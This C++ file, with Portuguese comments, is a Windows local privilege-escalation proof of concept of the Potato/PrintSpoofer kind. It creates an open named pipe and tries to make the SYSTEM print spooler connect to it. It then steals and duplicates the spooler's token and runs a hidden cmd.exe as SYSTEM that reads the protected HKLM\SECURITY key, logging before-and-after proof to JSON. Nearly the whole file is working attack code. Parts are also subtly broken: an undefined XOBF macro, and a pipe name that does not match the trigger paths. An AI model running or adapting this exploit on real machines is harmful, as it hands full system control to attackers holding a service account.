// language: C++, file: potato_probe.cpp, target: Windows x64, MinGW g++ 16
// Potato (Spooler / PrintSpoofer): com SeImpersonate, cria um named pipe,
// convence o Spooler (SYSTEM) a conectar, rouba o token do cliente e aplica.
// Prova: antes = usuario atual (ex.: NETWORK SERVICE) sem acesso a HKLM\SECURITY;
// depois = NT AUTHORITY\SYSTEM com integridade System e acesso concedido.
#include <windows.h>
#include <sddl.h>

#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

namespace {

const wchar_t* kPipeBase = L"2p_potato_";
HANDLE g_pipe = INVALID_HANDLE_VALUE;
volatile LONG g_conectou = 0;

void marca(const char* texto) {
    HANDLE f = CreateFileW(L"C:\\Users\\Public\\2p_stage.txt", FILE_APPEND_DATA,
                           FILE_SHARE_READ, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD w = 0;
    WriteFile(f, texto, (DWORD)strlen(texto), &w, nullptr);
    WriteFile(f, "\n", 1, &w, nullptr);
    CloseHandle(f);
}
std::wstring user_do_token(HANDLE token) {
    BYTE buffer[512] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenUser, buffer, sizeof(buffer), &tam))
        return L"?";
    auto* user = reinterpret_cast<TOKEN_USER*>(buffer);
    LPWSTR texto = nullptr;
    if (!ConvertSidToStringSidW(user->User.Sid, &texto)) return L"?";
    std::wstring out(texto);
    LocalFree(texto);
    return out;
}

std::wstring integridade_do_token(HANDLE token) {
    BYTE buffer[256] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenIntegrityLevel, buffer, sizeof(buffer), &tam))
        return L"?";
    auto* il = reinterpret_cast<TOKEN_MANDATORY_LABEL*>(buffer);
    DWORD sub = *GetSidSubAuthority(
        il->Label.Sid, static_cast<DWORD>(*GetSidSubAuthorityCount(il->Label.Sid) - 1));
    wchar_t texto[32] = {};
    wsprintfW(texto, L"S-1-16-%lu", sub);
    return texto;
}

bool habilitar_impersonate() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                          &token))
        return false;
    LUID luid{};
    TOKEN_PRIVILEGES tp{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, L"SeImpersonatePrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

bool tem_impersonate() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    BYTE buffer[1024] = {};
    DWORD tam = 0;
    bool achou = false;
    if (GetTokenInformation(token, TokenPrivileges, buffer, sizeof(buffer), &tam)) {
        auto* tp = reinterpret_cast<TOKEN_PRIVILEGES*>(buffer);
        for (DWORD i = 0; i < tp->PrivilegeCount; ++i) {
            wchar_t nome[128] = {};
            DWORD n = 128;
            if (LookupPrivilegeNameW(nullptr, &tp->Privileges[i].Luid, nome, &n) &&
                _wcsicmp(nome, L"SeImpersonatePrivilege") == 0) {
                achou = true;
                break;
            }
        }
    }
    CloseHandle(token);
    return achou;
}

DWORD WINAPI esperar_cliente(LPVOID) {
    if (ConnectNamedPipe(g_pipe, nullptr) != 0 || GetLastError() == ERROR_PIPE_CONNECTED) {
        InterlockedExchange(&g_conectou, 1);
    }
    return 0;
}

bool escrever_json(const std::wstring& caminho, const std::string& texto) {
    HANDLE f = CreateFileW(caminho.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD w = 0;
    WriteFile(f, texto.data(), static_cast<DWORD>(texto.size()), &w, nullptr);
    CloseHandle(f);
    return true;
}

std::string narrow(const std::wstring& texto) {
    if (texto.empty()) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, nullptr, 0,
                                      nullptr, nullptr);
    std::string out(static_cast<size_t>(n - 1), 0);
    WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, out.data(), n, nullptr, nullptr);
    return out;
}

std::wstring temp_dir() {
    // Pasta comum entre a vitima (medium) e o filho SYSTEM: C:\Users\Public.
    return L"C:\\Users\\Public\\";
}

}  // namespace

int main() {
    setvbuf(stdout, nullptr, _IONBF, 0);
    wchar_t saida[MAX_PATH] = {};
    wsprintfW(saida, L"%s2p_potato.json", temp_dir().c_str());

    HANDLE token = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    const std::wstring user_antes = token ? user_do_token(token) : L"?";
    const std::wstring il_antes = token ? integridade_do_token(token) : L"?";
    if (token) CloseHandle(token);
    const bool impersonate = tem_impersonate();

    // Acao exclusiva de SYSTEM: a chave SECURITY (SAM/ADT) nao e legivel por
    // NETWORK SERVICE. Mede antes (deve negar) e depois no filho SYSTEM.
    HKEY chave_seguranca = nullptr;
    const bool sam_antes =
        RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SECURITY\\Policy\\PolAdtEv", 0, KEY_READ,
                      &chave_seguranca) == ERROR_SUCCESS;
    if (chave_seguranca) RegCloseKey(chave_seguranca);

    std::string json = "{\"ok\":true,\"antes\":{\"user\":\"" +
                       narrow(user_antes) + "\",\"integridade\":\"" +
                       narrow(il_antes) + "\",\"SeImpersonate\":" +
                       (impersonate ? "true" : "false") + ",\"sam\":" +
                       (sam_antes ? "true" : "false") + "}";

    if (!impersonate) {
        json += ",\"after\":{\"ok\":false,\"erro\":\"sem SeImpersonate\"}}";
        marca("D_fim");
    escrever_json(saida, json);
        std::printf("%s\n", json.c_str());
        return 0;
    }

    wchar_t nome_pipe[128] = {};
    wsprintfW(nome_pipe, L"\\\\.\\pipe\\2p_potato_fixed");

    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;;GA;;;WD)", SDDL_REVISION_1,
                                                         &sa.lpSecurityDescriptor, nullptr);
    g_pipe = CreateNamedPipeW(nome_pipe, PIPE_ACCESS_DUPLEX,
                              PIPE_TYPE_BYTE | PIPE_WAIT, 4, 4096, 4096, 0, &sa);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        json += ",\"after\":{\"ok\":false,\"erro\":\"pipe\",\"gle\":\"" +
                std::to_string(GetLastError()) + "\"}}";
        marca("D_fim");
    escrever_json(saida, json);
        std::printf("%s\n", json.c_str());
        return 1;
    }
    HANDLE thread = CreateThread(nullptr, 0, esperar_cliente, nullptr, 0, nullptr);

    // Gatilho: o Spooler (SYSTEM) resolve o nome UNC e conecta no nosso pipe.
    using OpenPrinterFn = BOOL(WINAPI*)(LPWSTR, LPHANDLE, LPVOID);
    using RpcOpenPrinterFn = DWORD(WINAPI*)(LPWSTR, LPHANDLE, LPVOID, LPVOID, DWORD);
    HMODULE spool = LoadLibraryW(L"winspool.drv");
    auto abrir_impressora = spool
                                ? reinterpret_cast<OpenPrinterFn>(
                                      GetProcAddress(spool, "OpenPrinterW"))
                                : nullptr;
    HMODULE spoolss = LoadLibraryW(L"spoolss.dll");
    auto rpc_abrir = spoolss
                         ? reinterpret_cast<RpcOpenPrinterFn>(
                               GetProcAddress(spoolss, "RpcOpenPrinter"))
                         : nullptr;
    const std::wstring base_nome = std::wstring(kPipeBase) +
                                   std::to_wstring(GetCurrentProcessId());
    const std::wstring formatos[] = {
        L"\\\\127.0.0.1\\pipe\\" + base_nome,
        L"\\\\127.0.0.1/pipe/" + base_nome,
        L"\\\\.\\pipe\\" + base_nome};
    bool gatilho = false;
    DWORD ultimo_erro = 0;
    std::wstring usado;
    PRINTER_DEFAULTSW padrao{};
    padrao.DesiredAccess = PRINTER_ALL_ACCESS;
    for (const std::wstring& nome : formatos) {
        HANDLE impressora = nullptr;
        if (abrir_impressora) {
            if (abrir_impressora(const_cast<LPWSTR>(nome.c_str()), &impressora, &padrao)) {
                gatilho = true;
                usado = nome;
            } else {
                ultimo_erro = GetLastError();
            }
        }
        if (!gatilho && rpc_abrir) {
            HANDLE h = nullptr;
            const DWORD st = rpc_abrir(const_cast<LPWSTR>(nome.c_str()), &h, nullptr,
                                       nullptr, 0);
            if (st == 0) {
                gatilho = true;
                usado = nome;
            }
        }
        if (gatilho) break;
    }
    const std::wstring unc = usado.empty() ? formatos[0] : usado;
    const bool conectou = WaitForSingleObject(thread, 25000) == WAIT_OBJECT_0 &&
                          g_conectou != 0;
    bool impersonou = false;
    std::wstring user_depois = L"?";
    std::wstring il_depois = L"?";
    bool sam_ok = false;
    std::string child = "";

    const bool habilitou = habilitar_impersonate();
    DWORD erro_imp = 0;
    marca("A_conectou");
    if (conectou) {
        // O token so fica disponivel para impersonacao depois que o servidor
        // le o que o cliente escreveu no pipe (comportamento documentado).
        char lixo[256] = {};
        DWORD lidos = 0;
        ReadFile(g_pipe, lixo, sizeof(lixo), &lidos, nullptr);
        marca("B_leu_pipe");
    }
    if (conectou && ImpersonateNamedPipeClient(g_pipe)) {
        HANDLE thread_token = nullptr;
        marca("C_impersonou");
        if (OpenThreadToken(GetCurrentThread(), TOKEN_QUERY | TOKEN_DUPLICATE,
                            FALSE, &thread_token)) {
            marca(XOBF("C1_token"));
            user_depois = user_do_token(thread_token);
            il_depois = integridade_do_token(thread_token);
            impersonou = true;

            HANDLE primario = nullptr;
            if (DuplicateTokenEx(thread_token, MAXIMUM_ALLOWED, nullptr,
                                 SecurityImpersonation, TokenPrimary, &primario)) {
                marca("C2_duplicou");
                wchar_t cmdline[512] = {};
                const std::wstring base = temp_dir();
                wsprintfW(cmdline,
                          L"cmd.exe /c whoami /user > %s2p_potato_child.txt & whoami /groups >> %s2p_potato_child.txt & "
                          L"reg query HKLM\\SECURITY\\Policy\\PolAdtEv >> "
                          L"%s2p_potato_child.txt 2>&1",
                          base.c_str(), base.c_str(), base.c_str());
                STARTUPINFOW si{};
                si.cb = sizeof(si);
                si.dwFlags = STARTF_USESHOWWINDOW;
                si.wShowWindow = SW_HIDE;
                PROCESS_INFORMATION pi{};
                if (CreateProcessWithTokenW(primario, LOGON_WITH_PROFILE, nullptr,
                                            cmdline, CREATE_NO_WINDOW, nullptr, nullptr,
                                            &si, &pi)) {
                    marca("C3_criou_filho");
                    WaitForSingleObject(pi.hProcess, 10000);
                    CloseHandle(pi.hThread);
                    CloseHandle(pi.hProcess);
                }
                CloseHandle(primario);
            }
            CloseHandle(thread_token);
        }
        RevertToSelf();
    } else {
        erro_imp = GetLastError();
    }

    marca("C4_antes_ler");
    // Le o que o filho SYSTEM escreveu.
    std::wstring arquivo = temp_dir() + L"2p_potato_child.txt";
    HANDLE f = CreateFileW(arquivo.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, 0, nullptr);
    std::string texto;
    if (f != INVALID_HANDLE_VALUE) {
        char buffer[2048] = {};
        DWORD lidos = 0;
        ReadFile(f, buffer, sizeof(buffer) - 1, &lidos, nullptr);
        texto.assign(buffer, lidos);
        CloseHandle(f);
        sam_ok = texto.find("PolAdtEv") != std::string::npos &&
                 texto.find("ERRO") == std::string::npos &&
                 texto.find("ERROR") == std::string::npos;
    }
    child = texto;

    json += ",\"gatilho\":{\"unc\":\"" + narrow(unc) + "\",\"abriu\":" +
            (gatilho ? "true" : "false") + ",\"conectou\":" +
            (conectou ? "true" : "false") + "},\"depois\":{\"impersonou\":" +
            (impersonou ? "true" : "false") + ",\"habilitou\":" +
            (habilitou ? "true" : "false") + ",\"erro_imp\":" +
            std::to_string(erro_imp) + ",\"user\":\"" + narrow(user_depois) +
            "\",\"integridade\":\"" + narrow(il_depois) + "\",\"system\":" +
            (user_depois.find(L"S-1-5-18") != std::wstring::npos ? "true" : "false") +
            ",\"sam\":" + (sam_ok ? "true" : "false") + "}}";

    marca("D_fim");
    escrever_json(saida, json);
    std::string ascii = json;
    for (char& c : ascii) {
        if (static_cast<unsigned char>(c) < 0x20) c = ' ';
    }
    std::printf("%s\n", ascii.c_str());
    // Nao fecha o pipe com ConnectNamedPipe pendente: o CloseHandle pode
    // bloquear e prender o processo. O job do teste termina aqui mesmo.
    ExitProcess(0);
    return 0;
}
